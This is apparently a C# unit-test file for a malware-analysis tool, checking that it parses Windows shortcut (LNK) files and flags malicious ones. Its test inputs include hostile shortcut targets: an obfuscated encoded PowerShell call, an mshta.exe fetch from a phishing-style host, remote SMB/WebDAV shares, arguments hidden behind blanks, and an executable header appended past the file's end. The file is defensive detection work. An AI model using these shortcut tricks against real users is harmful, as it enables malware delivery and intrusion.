using System.Diagnostics;
using System.Text;
using NineLives.Core.Models;
using NineLives.Core.Services;
using Xunit;

namespace NineLives.Tests;

/// <summary>What a Windows shortcut opens, wherever it says so.</summary>
public sealed class ShortcutFileTests
{
    /// <summary>The example of the specification, MS-SHLLINK section 3.1.</summary>
    private const string Example =
        "TAAAAAEUAgAAAAAAwAAAAAAAAEabAAgAIAAAANDp7vIVFckB0Onu8hUVyQHQ6e7yFRXJAQAAAAAAAAAAAQAAAAAAAAAAAAAAAAAAAL0AFAAfUOBP0CDqOmkQotgIACswMJ0ZAC9DOlwAAAAAAAAAAAAAAAAAAAAA" +
        "AAAARgAxAAAAAAAsOWmjEAB0ZXN0AAAyAAcABADvviw5ZaMsOWmjJgAAAAMeAAAAAPUeAAAAAAAAAAAAAHQAZQBzAHQAAAAUAEgAMgAAAAAALDlpoyAAYS50eHQANAAHAAQA774sOWmjLDlpoyYAAAAtbgAAAACW" +
        "AQAAAAAAAAAAAABhAC4AdAB4AHQAAAAUAAAAPAAAABwAAAABAAAAHAAAAC0AAAAAAAAAOwAAABEAAAADAAAAgYp6MBAAAAAAQzpcdGVzdFxhLnR4dAAABwAuAFwAYQAuAHQAeAB0AAcAQwA6AFwAdABlAHMAdABg" +
        "AAAAAwAAoFgAAAAAAAAAY2hyaXMteHBzAAAAAAAAAEB4x5RH+sdGs1ZcLca20RXsRs17In/dEZSZABNyFodKQHjHlEf6x0azVlwtxrbRFexGzXsif90RlJkAE3IWh0oAAAAA";

    private const string Cmd = @"C:\Windows\System32\cmd.exe";

    private static readonly StaticArtifactAnalyzer Analyzer = new(new IocExtractor());

    [Fact]
    public void ExampleOfTheSpecification_IsRead()
    {
        var result = Analyze(Convert.FromBase64String(Example));

        Assert.Equal(("Windows Shortcut (LNK)", ThreatVerdict.Benign), (result.DetectedFileType, result.Verdict));
        Assert.Contains(@"The shortcut opens 'C:\test\a.txt'.", result.Findings);
        Assert.Contains("The shortcut was made on a computer with the name 'chris-xps'.", result.Findings);
    }

    [Theory]
    [InlineData(Cmd, "/c start run.exe", "NL-YARA-023")]
    [InlineData(Cmd, "/c p^o^w^e^r^s^h^e^l^l -e^n^c AAAA", "NL-YARA-001")]
    [InlineData(@"C:\Windows\System32\forfiles.exe", "/c calc", "NL-YARA-023")]
    [InlineData(@"C:\Tools\start.exe", "powershell.exe a.ps1", "NL-YARA-023")]
    [InlineData(@"%ComSpec%", "/c mshta.exe https://files.sign-in.cfd/a", "NL-YARA-002")]
    [InlineData(@"\\files.sign-in.cfd@SSL\share\a.exe", "", "NL-YARA-022")]
    [InlineData(@"\\45.13.7.9\share\a.pdf", "", "NL-YARA-022")]
    public void CommandOrShare_IsFound(string target, string arguments, string rule)
    {
        var result = Analyze(Shortcut(target, arguments));

        Assert.Contains(result.MatchedRules, r => r.RuleId == rule);
        Assert.NotEqual(ThreatVerdict.Benign, result.Verdict);
    }

    /// <summary>Windows takes the first that works, and shows another one in the properties.</summary>
    [Fact]
    public void TargetIsFound_WhereverItIs()
    {
        byte[] file = Shortcut(@"C:\Reports\a.pdf", "/c calc");
        byte[] environment = [0x14, 3, 0, 0, 1, 0, 0, 0xA0, .. Fixed(Encoding.Latin1.GetBytes(Cmd), 260), .. Fixed(Encoding.Unicode.GetBytes(Cmd), 520)];
        byte[] icon = [0x14, 3, 0, 0, 7, 0, 0, 0xA0, .. Fixed([], 260), .. Fixed(Encoding.Unicode.GetBytes(@"\\45.13.7.9\share\a.ico"), 520)];

        Assert.DoesNotContain(Analyze(file).MatchedRules, r => r.RuleId == "NL-YARA-023");
        Assert.Contains(Analyze([.. file[..^4], .. environment, .. new byte[4]]).MatchedRules, r => r.RuleId == "NL-YARA-023");
        Assert.Contains(Analyze([.. file[..^4], .. icon, .. new byte[4]]).MatchedRules, r => r.RuleId == "NL-YARA-022");
    }

    [Fact]
    public void HiddenPartsOfAShortcut_MakeItSuspicious()
    {
        var file = Shortcut(@"C:\Reports\a.pdf", "");

        Assert.Equal(ThreatVerdict.Benign, Analyze(file).Verdict);
        Assert.Contains(Analyze([.. file, .. "MZ"u8, .. new byte[500], 1]).Findings, f => f.Contains("503 more bytes behind the end"));
        Assert.Contains(Analyze(Shortcut(Cmd, new string(' ', 300) + "/c calc")).Findings, f => f.Contains("behind blanks"));
        Assert.Equal(ThreatVerdict.Suspicious, Analyze(Shortcut(@"C:\a.exe", $"a{new string('\n', 300)}b")).Verdict);
    }

    /// <summary>Each version of Windows puts more in front of the long name of a file.</summary>
    [Theory]
    [InlineData(3, 12)]
    [InlineData(7, 30)]
    [InlineData(8, 34)]
    [InlineData(9, 38)]
    public void LongName_IsFoundInEveryVersion(byte version, int distance)
    {
        static byte[] Item(params byte[] content) => [(byte)(content.Length + 2), 0, .. content];
        byte[] name = [.. "invoice for ana.cmd\0"u8.ToArray().SelectMany(b => new byte[] { b, 0 })];
        byte[] extension = [(byte)(distance + 8 + name.Length + 2), 0, version, 0, 4, 0, 0xEF, 0xBE, .. new byte[distance], .. name, 14, 0];
        byte[] items = [.. Item([0x1F, 0x50, .. new byte[16]]), .. Item([0x2F, .. "C:\\\0"u8]), .. Item([0x32, 0, .. new byte[10], .. "INVOIC~1.CMD\0\0"u8, .. extension]), 0, 0];
        byte[] file = [0x4C, 0, 0, 0, 1, 0x14, 2, 0, 0, 0, 0, 0, 0xC0, 0, 0, 0, 0, 0, 0, 0x46, 1, .. new byte[55], .. BitConverter.GetBytes((ushort)items.Length), .. items, .. new byte[4]];

        Assert.Contains(@"The shortcut opens 'C:\invoice for ana.cmd'.", Analyze(file).Findings);
    }

    [Fact]
    public void FileInTheNetworkNeighbourhood_IsFound()
    {
        byte[] item = [0x42, 1, 0x80, .. @"\\45.13.7.9\share"u8, 0];
        byte[] items = [(byte)(item.Length + 2), 0, .. item, 0, 0];

        Assert.Contains(Analyze([0x4C, 0, 0, 0, 1, 0x14, 2, 0, 0, 0, 0, 0, 0xC0, 0, 0, 0, 0, 0, 0, 0x46, 1, .. new byte[55], .. BitConverter.GetBytes((ushort)items.Length), .. items, .. new byte[4]]).MatchedRules, r => r.RuleId == "NL-YARA-022");
    }

    /// <summary>Windows also notes the share that a local folder is a part of. A real one can be the target.</summary>
    [Theory]
    [InlineData(@"\\DESKTOP-1\Users", 3, ThreatVerdict.Benign)]
    [InlineData(@"\\DESKTOP-1\Users", 2, ThreatVerdict.Unknown)]
    [InlineData(@"\\files.sign-in.cfd\share", 3, ThreatVerdict.Suspicious)]
    public void ShareOfALocalFolder_IsNothingUnusual(string share, byte kind, ThreatVerdict verdict)
    {
        byte[] local = [.. "C:\\Users\0"u8], network = [.. Encoding.ASCII.GetBytes(share), 0], end = [.. "Ana\\a.pdf\0"u8];
        const int header = 28, networkHeader = 20;
        var networkStart = header + local.Length;
        byte[] info = [.. BitConverter.GetBytes(networkStart + networkHeader + network.Length + end.Length), header, 0, 0, 0, kind, 0, 0, 0, 0, 0, 0, 0, header, 0, 0, 0, (byte)networkStart, 0, 0, 0, (byte)(networkStart + networkHeader + network.Length), 0, 0, 0,
            .. local, .. BitConverter.GetBytes(networkHeader + network.Length), 2, 0, 0, 0, networkHeader, 0, 0, 0, .. new byte[8], .. network, .. end];
        byte[] file = [0x4C, 0, 0, 0, 1, 0x14, 2, 0, 0, 0, 0, 0, 0xC0, 0, 0, 0, 0, 0, 0, 0x46, 2, .. new byte[55], .. info, .. new byte[4]];

        Assert.Equal(verdict, Analyze(file).Verdict);
    }

    /// <summary>What is not in the shortcut was not looked at.</summary>
    [Theory]
    [InlineData(@"C:\Program Files\App\app.exe", "", ThreatVerdict.Unknown)]
    [InlineData(@"C:\Reports\a.pdf", "/x", ThreatVerdict.Unknown)]
    [InlineData(@"\\fileserver\reports\a.pdf", "", ThreatVerdict.Unknown)]
    [InlineData(@"\\10.1.2.3\reports\a.pdf", "", ThreatVerdict.Unknown)]
    [InlineData("", "", ThreatVerdict.Unknown)]
    [InlineData(@"C:\Reports", "", ThreatVerdict.Benign)]
    public void WhatTheShortcutOpens_DecidesWhetherSomethingIsMissing(string target, string arguments, ThreatVerdict verdict)
    {
        var result = Analyze(Shortcut(target, arguments));

        Assert.Empty(result.MatchedRules);
        Assert.Equal(verdict, result.Verdict);
    }

    [Fact]
    public void DamagedShortcuts_AreReadWithoutFailing()
    {
        var example = Convert.FromBase64String(Example);
        Assert.All(Enumerable.Range(76, 60), length => Assert.Equal(ThreatVerdict.Unknown, Analyze(example[..length]).Verdict));

        var failures = new List<Exception>();
        var analyzer = new StaticArtifactAnalyzer(new IocExtractor(), failures.Add);
        var random = new Random(1);
        var clock = Stopwatch.StartNew();
        for (var round = 0; round < 5000; round++)
        {
            var damaged = (byte[])example.Clone();
            for (var i = 0; i < 1 + (round % 5); i++)
            {
                damaged[random.Next(20, damaged.Length)] = (byte)(random.Next(3) == 0 ? 0xFF : random.Next(256));
            }

            analyzer.Analyze("a.lnk", damaged);
        }

        Assert.Empty(failures);
        Assert.True(clock.Elapsed < TimeSpan.FromSeconds(10), $"took {clock.Elapsed}");
    }

    private static StaticArtifactAnalysisResult Analyze(byte[] file) => Analyzer.Analyze("a.lnk", file);

    /// <summary>A shortcut whose target is only a relative path, which can be any text.</summary>
    private static byte[] Shortcut(string target, string arguments)
    {
        static byte[] Text(string value) => [.. BitConverter.GetBytes((ushort)value.Length), .. Encoding.Unicode.GetBytes(value)];
        const byte relativePath = 8, withArguments = 0x20, unicode = 0x80;
        byte[] header = [0x4C, 0, 0, 0, 1, 0x14, 2, 0, 0, 0, 0, 0, 0xC0, 0, 0, 0, 0, 0, 0, 0x46, relativePath | withArguments | unicode, .. new byte[55]];
        return [.. header, .. Text(target), .. Text(arguments), .. new byte[4]];
    }

    private static byte[] Fixed(byte[] value, int length) => [.. value, .. new byte[length - value.Length]];
}
